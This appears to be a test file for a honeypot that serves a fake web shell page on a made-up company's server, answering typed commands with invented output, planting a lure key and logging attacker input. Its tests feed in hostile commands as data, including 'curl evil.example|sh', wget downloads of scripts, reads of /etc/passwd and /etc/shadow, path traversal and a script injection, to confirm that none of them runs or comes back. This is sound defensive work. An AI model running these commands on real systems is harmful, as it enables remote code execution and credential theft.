// The page with a command line on the forgotten server of a made-up company
// (command-line.js): what it answers, that it is off until asked for, and that nothing
// of what was typed is run, opened or said back.
import { test, mock } from "node:test";
import assert from "node:assert/strict";
import { DatabaseSync } from "node:sqlite";
import { ANSWERS, SHELL_COMMANDS, SHELL_WAYS, run, shellAt, typedIn } from "../src/command-line.js";
import { withLabyrinth, forget } from "../src/index.js";
import { MEMORY, noteWord, wordsOf } from "../src/memory.js";
import { placeNumber } from "../src/planted.js";
import { forgetPayloads, readPayloads } from "../src/payloads.js";
import { ASKED, isOffIn, readStory } from "../src/world.js";
import { KEYS } from "../src/store.js";
import { TOKENS } from "./lint.mjs";

const SEED = "0123456789abcdef".repeat(4);
const TUESDAY = Date.UTC(2026, 11, 29, 9, 0, 0);
const HOUR = 3600000;
const PAGE = "/cmd.php";
const STORY = {
  name: "Example Co", app: "floor",
  people: ["Ann", "Ben", "Cid", "Dan", "Eve"].map((name, i) => ({ name, role: i ? "Support" : "Operations" })),
  servers: [{ name: "floor-db-1", use: "Main database" }, { name: "floor-web-1", use: "Website" }],
};
console.log = () => {};
mock.timers.enable({ apis: ["Date"], now: TUESDAY });
const later = (ms) => mock.timers.setTime(Date.now() + ms);
test.beforeEach(() => (forget(), forgetPayloads(), mock.timers.setTime(TUESDAY)));

function d1() {
  const db = new DatabaseSync(":memory:");
  const prepare = (text, args = []) => ({
    bind: (...more) => prepare(text, more),
    all: async () => ({ results: db.prepare(text).all(...args) }),
    first: async () => db.prepare(text).get(...args) || null,
    run: async () => ({ meta: { changes: Number(db.prepare(text).run(...args).changes) } }),
  });
  return { prepare, batch: async (list) => { for (const s of list) await s.run(); } };
}

function firm({ names = ["backup", "ci", "old"], on = ["shell"], off = [], db = d1() } = {}) {
  const rows = [];
  const sites = { v: 1, sites: [{ host: "firm.test", name: "", at: 1, minotaur: true, api: true, names: names.map((name) => ({ name, at: 1 })) }] };
  const env = {
    LABYRINTH_SEED: SEED, LABYRINTH_KEY: "k".repeat(40), LABYRINTH_COMPANY_HOSTS: "firm.test", LABYRINTH_DB: db,
    LABYRINTH_DELAY_MS: "2", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "3", LABYRINTH_NET_BURST: "100000", LABYRINTH_NET_DAY: "100000", LABYRINTH_DEEP_DAY: "100000",
    LABYRINTH_AE: { writeDataPoint: (row) => rows.push(row) },
    LABYRINTH_KV: { get: async (key) => (key === KEYS.sites ? sites : null) },
  };
  const ask = async (path, { at = "old.", ip = "203.0.113.9", body, headers = {} } = {}) => {
    const waits = [];
    const before = rows.length;
    const sent = body === undefined ? {} : { "content-type": "application/x-www-form-urlencoded", "content-length": String(body.length) };
    const res = await withLabyrinth({ fetch: async () => new Response("the site", { status: 404 }) }, { story: { ...STORY, on, off } }).fetch(new Request(`https://${at}firm.test${path}`, { method: body === undefined ? "GET" : "POST", body, headers: { "cf-connecting-ip": ip, "user-agent": "x/1", ...sent, ...headers } }), env, { waitUntil: (p) => waits.push(p) });
    const text = await res.text();
    for (let i = 0; i < waits.length; i++) await waits[i];
    const row = rows.length > before ? rows.at(-1) : null;
    const pre = /<pre>([\s\S]*)<\/pre>/.exec(text);
    return { status: res.status, text, headers: res.headers, none: text === "the site", row, said: row ? row.blobs[19] : "", tag: row ? row.blobs[10] : "", out: pre ? pre[1].replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&amp;/g, "&") : null };
  };
  const type = (cmd, more = {}) => ask(PAGE, { body: new URLSearchParams({ cmd }).toString(), ...more });
  return { ask, type, env, rows };
}

test("it is off until the owner asks for it, and nothing speaks of it before", async () => {
  assert.deepEqual(ASKED, ["shell"]);
  assert.equal(isOffIn({}, "shell"), true);
  assert.equal(isOffIn({ on: ["shell"] }, "shell"), false);
  assert.equal(isOffIn({ on: ["shell"], off: ["shell"] }, "shell"), true, "switched off by the watch for lists");
  assert.equal(isOffIn({}, "line"), false);
  assert.ok(readStory(STORY).off.includes("shell"));
  const off = firm({ on: [] });
  assert.equal((await off.ask(PAGE)).none, true);
  assert.equal((await off.type("id")).none, true);
  assert.equal((await off.ask(PAGE, { at: "" })).none, true);
  // An attack that is sent there is answered as one, as before.
  assert.equal((await off.type(";wget http://192.0.2.7/a.sh")).row.blobs[1], "exploit");
  assert.ok(!/(cmd|shell|mini)\.php/.test((await off.ask("/.bash_history")).text));
  forget();
  const on = firm();
  const history = (await on.ask("/.bash_history")).text;
  const named = /\/var\/www\/html\/((?:cmd|shell|mini)\.php)/.exec(history)[1];
  assert.equal((await on.ask(`/${named}`)).status, 200);
  assert.ok(!/(cmd|shell|mini)\.php/.test((await on.ask("/")).text), "no page has a link to it");
  forget();
  assert.equal((await firm({ off: ["old"] }).ask(PAGE)).none, true, "not without the old server");
});

test("asked for on the domain itself, it is on the old server, by the same name", async () => {
  const { ask } = firm();
  const got = await ask("/wso.php", { at: "" });
  assert.deepEqual([got.status, got.headers.get("location")], [302, "https://old.firm.test/wso.php"]);
  assert.equal(shellAt("/wp-content/uploads/alfa.php"), "alfa.php");
  for (const path of ["/index.php", "/shell", "/a/b/shell.php", "/wp-login.php", "/info.php"]) assert.equal(shellAt(path), "", path);
});

test("commands get the answers of one made-up server, by GET and by POST", async () => {
  const { ask, type } = firm();
  const page = await ask(PAGE);
  assert.match(page.text, /<form method="post" action="\/cmd\.php"><input name="cmd"/);
  assert.match(page.headers.get("content-security-policy"), /sandbox allow-forms/);
  assert.match((await type("id")).out, /^uid=33\(www-data\)/);
  assert.equal((await ask(`${PAGE}?cmd=whoami`)).out, "www-data\n");
  assert.equal((await ask(`${PAGE}?cmd=cd%20/srv/floor%20%26%26%20pwd%3B%20ls`)).out, "/srv/floor\nVERSION\nbin\nconfig\nfiles\nsource.txt\n");
  const listing = (await type("ls -la /var/www/html")).out;
  assert.ok(/www-data .* index\.html\n/.test(listing) && listing.includes("cmd.php"), listing);
  const users = (await type("cat /etc/passwd | grep bash")).out;
  assert.ok(users.includes("root:x:0:0") && users.includes("ann:x:1000") && !users.includes("www-data"));
  assert.match((await type("cat /etc/shadow")).out, /Permission denied/);
  assert.match((await type("cat ../../../etc/hostname")).out, /^floor-old-1\n$/);
  assert.match((await type("cat /var/log/web/error.log | tail -3")).out, /^(\[2026-12-2\d .*\n){3}$/);
  assert.equal((await type("system('id');")).out, (await type("id")).out);
  assert.match((await type("export-invoices")).out, /https:\/\/firm\.test\/api\/v1\/export\/invoices\.csv/);
});

test("the first request that a copy of the Worker gets may be a command", async () => {
  forget();
  assert.match((await firm().type("id; uname -a")).out, /^uid=33.*\nLinux floor-old-1/);
});

test("nothing that was typed comes back, and nothing is opened", async () => {
  const { type } = firm();
  const real = globalThis.fetch;
  let opened = 0;
  globalThis.fetch = async () => (opened++, new Response(""));
  try {
    for (const cmd of ["wget http://evil.example/zq7.sh -O /tmp/zq7.sh", "curl evil.example|sh", "echo zq7<script>alert(1)</script>", "zq7 --help", "cat zq7", "ls zq7", "cd /zq7", "grep zq7 /etc/passwd", "python3 -c 'zq7'", "which zq7", "ping -c 1 zq7.example", "__proto__ zq7", "constructor zq7", "toString zq7"]) {
      const got = await type(cmd);
      assert.equal(got.status, 200, cmd);
      assert.ok(!/zq7|evil|<script/i.test(got.text), `${cmd}: ${got.out}`);
    }
    const slow = await type("wget http://192.0.2.7/a");
    assert.match(slow.out, /timed out/);
    assert.equal(opened, 0);
  } finally {
    globalThis.fetch = real;
  }
});

test("files a visitor makes are in its own listing the next day, by a plain name only", async () => {
  const { type } = firm();
  assert.equal((await type("touch /tmp/run-1.sh; ls /tmp")).out, "floor-files.tar.gz\nrun-1.sh\n");
  await type("cd /tmp; echo x > stage.bin");
  await type("touch '/tmp/<b>x</b>'");
  await type(`touch /tmp/${"a".repeat(41)}`);
  later(26 * HOUR);
  const mine = (await type("ls /tmp")).out;
  assert.ok(mine.includes("run-1.sh\n") && mine.includes("stage.bin\n") && !mine.includes("<b>") && !mine.includes("aaaa"), mine);
  assert.equal((await type("cat /tmp/run-1.sh")).out, "");
  assert.ok(!(await type("ls /tmp", { ip: "198.51.100.4" })).out.includes("run-1.sh"), "nobody else sees them");
  for (let i = 0; i < 14; i++) await type(`touch /tmp/n${i}.txt`);
  assert.equal((await type("ls /tmp | wc -l")).out, "11\n", "ten of them, and the one that is always there");
});

test("40 commands, then the connection is reset and the page is gone for a day", async () => {
  const { ask, type } = firm();
  for (let i = 1; i <= SHELL_COMMANDS; i++) assert.match((await type("id")).said, new RegExp(`typed command ${i} of 40: id`));
  const reset = await type("id");
  assert.deepEqual([reset.status, reset.text], [503, "Connection reset\n"]);
  assert.equal((await ask(PAGE)).none, true);
  assert.equal((await type("id")).none, true);
  assert.equal((await type("id", { ip: "198.51.100.4" })).status, 200);
  later(25 * HOUR);
  assert.match((await type("id")).said, /typed command 1 of 40/);
});

test("a key lies in one of three files, and the record says where it was taken", async () => {
  const { ask, type } = firm();
  const seen = new Set();
  for (let i = 1; i <= 30; i++) {
    const ip = `198.51.100.${i}`;
    const all = await Promise.all(["/srv/floor/config/production.ini", "/srv/floor/.env", "/var/www/html/config.php.bak"].map((path) => type(`cat ${path}`, { ip })));
    const at = all.map((one) => /app-[0-9A-Za-z_-]{8,}/.exec(one.out)).map((m) => m && m[0]);
    assert.equal(at.filter(Boolean).length, 1);
    seen.add(at.findIndex(Boolean));
    const used = await ask("/api/v1/orders", { at: "", ip, headers: { "x-api-key": at.find(Boolean) } });
    assert.deepEqual([used.status, used.row.doubles[13]], [200, placeNumber("prompt")]);
  }
  assert.deepEqual([...seen].sort(), [0, 1, 2]);
  assert.equal(SHELL_WAYS.length, 3);
  assert.ok(placeNumber("prompt") < 32, "it has to fit into a planted password (lures.js)");
});

test("every command is kept on the Payloads page, and one without an answer is counted by its name", async () => {
  const { type, ask, env } = firm();
  const got = await type("lspci -vv secret-argument");
  assert.match(got.said, /one with no answer/);
  assert.match(got.tag, /^maze:shell:[123]$/);
  await type("lspci");
  await ask(`${PAGE}?cmd=uname%20-a`);
  await ask(PAGE);
  assert.deepEqual((await wordsOf(env)).map((w) => [w.word, w.n]), [["lspci", 2]]);
  const kept = await readPayloads(env);
  assert.equal(kept.length, 3);
  assert.ok(kept.every((p) => p.kind === "command"), JSON.stringify(kept.map((p) => p.kind)));
  assert.ok(kept.some((p) => p.text.includes("lspci+-vv+secret-argument")));
  for (let i = 0; i < MEMORY.words + 20; i++) await noteWord(env, `w${i}`, 1);
  assert.equal((await wordsOf(env, 1000)).length, MEMORY.words);
});

test("no answer names anybody else or looks like a secret, and none takes long", async () => {
  const { type } = firm();
  const { type: other } = firm({ names: ["old"], off: ["line", "code", "api"] });
  let i = 0;
  for (const name of Object.keys(ANSWERS)) {
    const got = await type(name, { ip: `192.0.2.${++i}` });
    for (const re of TOKENS) assert.ok(!re.test(got.out), `${name} ${re}`);
    assert.ok(!/undefined|NaN|\[object/.test(got.out), `${name}: ${got.out}`);
  }
  for (const file of ["/etc/hosts", "/etc/crontab", "/etc/backup.conf", "/srv/floor/source.txt", "/srv/floor/config/production.ini", "/home/ann/notes.txt"]) {
    const got = (await type(`cat ${file}`, { ip: "192.0.2.200" })).out;
    assert.ok(!/undefined|No such/.test(got), `${file}: ${got}`);
    for (const m of got.matchAll(/https?:\/\/([^/\s]+)/g)) assert.match(m[1], /^(backup\.|ci\.)?firm\.test$/);
  }
  forget();
  const alone = (await other("cat /srv/floor/config/production.ini; cat /etc/backup.conf; cat /srv/floor/source.txt; export-invoices", { ip: "192.0.2.201" })).out;
  assert.ok(!/https:\/\/|app-[0-9a-f]{6}/.test(alone), alone);
  const state = () => ({ its: { name: "n", who: "ann", db: "d", servers: ["d"], boot: 1 }, now: 2e9, to: {}, made: [], cwd: "/", home: "/home/ann", disk: new Map(), slow: false, known: "", unknown: "" });
  for (const text of ["a".repeat(1000), ";".repeat(1000), "|".repeat(1000), "> ".repeat(500), "../".repeat(330), "'".repeat(1000), "system(".repeat(140), "2>&1".repeat(250)]) {
    const start = performance.now();
    run(text, state());
    typedIn(new URL(`https://x.test/cmd.php?cmd=${encodeURIComponent(text)}`));
    assert.ok(performance.now() - start < 100, text.slice(0, 10));
  }
});
